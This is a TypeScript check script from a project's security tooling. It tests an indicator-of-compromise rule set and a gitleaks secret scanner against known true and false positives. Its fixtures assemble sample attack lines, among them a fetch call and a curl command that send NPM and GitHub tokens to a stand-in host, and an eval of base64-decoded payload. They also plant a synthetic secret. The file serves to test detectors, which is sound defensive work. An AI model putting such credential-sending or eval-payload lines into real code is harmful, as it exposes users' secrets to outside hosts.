#!/usr/bin/env node

import { mkdirSync, realpathSync, writeFileSync } from 'node:fs';
import { dirname, join, relative } from 'node:path';
import process from 'node:process';
import { pathToFileURL } from 'node:url';

import { inScratch, scanDirectory } from './check-gitleaks-coverage.ts';
import { listedScannerFixtures, renderSecretPathConfigs } from './check-secret-path-policy.ts';
import { detectDropperPatterns } from './ioc-rules.ts';

export type ScannerCase = {
  readonly name: string;
  readonly finds: string | null;
  readonly fix: string;
  readonly scan: () => readonly string[];
};

export const findScannerCaseProblems = (cases: readonly ScannerCase[]): string[] =>
  cases.flatMap(({ name, finds, fix, scan }) => {
    const found = scan();
    if (finds === null) {
      return found.length
        ? [
            `${name} is a known false positive, but the scanner reported ${found.join(', ')}. ${fix}`,
          ]
        : [];
    }
    return found.includes(finds)
      ? []
      : [`${name} is a known true positive, but the scanner did not report ${finds}. ${fix}`];
  });

const call = (name: string): string => `${name}(`;
const environment = ['process', 'env'].join('.');
const npmToken = ['NPM', 'TOKEN'].join('_');
const githubToken = ['GITHUB', 'TOKEN'].join('_');
const iocFix =
  'Change the rule in scripts/security/ioc-rules.ts so that its fixtures in scripts/security/check-scanner-fixtures.ts hold';

const iocCase = ({
  name,
  finds,
  text,
}: {
  readonly name: string;
  readonly finds: string | null;
  readonly text: string;
}): ScannerCase => ({
  name: `The indicator-of-compromise fixture "${name}"`,
  finds,
  fix: iocFix,
  scan: () => detectDropperPatterns(text).map((match) => match.ruleId),
});

export const iocCases: readonly ScannerCase[] = [
  iocCase({
    name: 'test titles that name fetch beside an environment read',
    finds: null,
    text: `it('does not fetch the quote again', () => {\n  expect(${environment}.PATH).toBeDefined();\n});\n`,
  }),
  iocCase({
    name: 'base64 decoding alone',
    finds: null,
    text: `const bytes = ${call('atob')}encoded);\n`,
  }),
  iocCase({
    name: 'a fetch call that sends the npm token',
    finds: 'credential-exfil-shape',
    text: `await ${call('fetch')}'https://example.test', { body: ${environment}.${npmToken} });\n`,
  }),
  iocCase({
    name: 'a download command that posts the GitHub token',
    finds: 'credential-exfil-shape',
    text: `${['cu', 'rl'].join('')} -d "$${githubToken}" https://example.test\n`,
  }),
  iocCase({
    name: 'base64 decoding passed to eval',
    finds: 'base64-eval-exec',
    text: `${call('eval')}${call('atob')}payload));\n`,
  }),
];

const plantedParts = ['correct-horse-sec', 'ret-battery-staple', '-4271-tide'];
const secretLine = `const typedSecret = '${plantedParts.join('')}';\n`;
const allowMarker = ['gitleaks', 'allow'].join(':');
const listedPath = 'tests/listed-synthetic-secret.test.ts';
const gitleaksFix =
  'Keep scannerFixtures in scripts/security/secret-path-policy.json the one way to accept a static synthetic secret, and keep the scan in scripts/security/check-gitleaks-coverage.ts refusing inline allow markers';

const gitleaksTree = {
  [listedPath]: secretLine,
  'tests/unlisted-synthetic-secret.test.ts': secretLine,
  'tests/marked-synthetic-secret.test.ts': secretLine.replace('\n', ` // ${allowMarker}\n`),
};

const fixtureConfig = (): string =>
  renderSecretPathConfigs({
    gitignore: '\n\n',
    scannerFixtures: [
      ...listedScannerFixtures,
      {
        description: 'Synthetic secret that the scanner fixture check plants',
        paths: [listedPath],
        matchParts: plantedParts,
      },
    ],
  }).gitleaks;

const scanGitleaksTree = (gitleaks: string): ReadonlyMap<string, readonly string[]> =>
  inScratch('stendar-scanner-fixtures-', ({ tree, report }) => {
    for (const [file, contents] of Object.entries(gitleaksTree)) {
      mkdirSync(dirname(join(tree, file)), { recursive: true });
      writeFileSync(join(tree, file), contents);
    }
    const config = join(dirname(tree), 'gitleaks.toml');
    writeFileSync(config, fixtureConfig());
    const found = new Map<string, string[]>();
    for (const finding of scanDirectory({ gitleaks, config, tree, report })) {
      const file = relative(tree, finding.File);
      found.set(file, [...(found.get(file) ?? []), finding.RuleID]);
    }
    return found;
  });

export const gitleaksCases = (gitleaks: string): readonly ScannerCase[] => {
  let found: ReadonlyMap<string, readonly string[]> | undefined;
  const ruleIdsIn = (file: string) => (): readonly string[] => {
    found ??= scanGitleaksTree(gitleaks);
    return found.get(file) ?? [];
  };
  return [
    {
      name: 'The gitleaks fixture "a static synthetic secret at a path its scanner fixture lists"',
      finds: null,
      fix: gitleaksFix,
      scan: ruleIdsIn(listedPath),
    },
    {
      name: 'The gitleaks fixture "the same secret at a path no scanner fixture lists"',
      finds: 'generic-api-key',
      fix: gitleaksFix,
      scan: ruleIdsIn('tests/unlisted-synthetic-secret.test.ts'),
    },
    {
      name: 'The gitleaks fixture "the same secret behind an inline allow marker"',
      finds: 'generic-api-key',
      fix: gitleaksFix,
      scan: ruleIdsIn('tests/marked-synthetic-secret.test.ts'),
    },
  ];
};

function main(): number {
  const args = process.argv.slice(2);
  if (args.length > 1) throw new Error('Usage: check-scanner-fixtures.ts [gitleaks-binary]');
  const problems = findScannerCaseProblems([...iocCases, ...gitleaksCases(args[0] ?? 'gitleaks')]);
  for (const problem of problems) process.stderr.write(`${problem}.\n`);
  return problems.length ? 1 : 0;
}

if (process.argv[1] && import.meta.url === pathToFileURL(realpathSync(process.argv[1])).href) {
  process.exitCode = main();
}
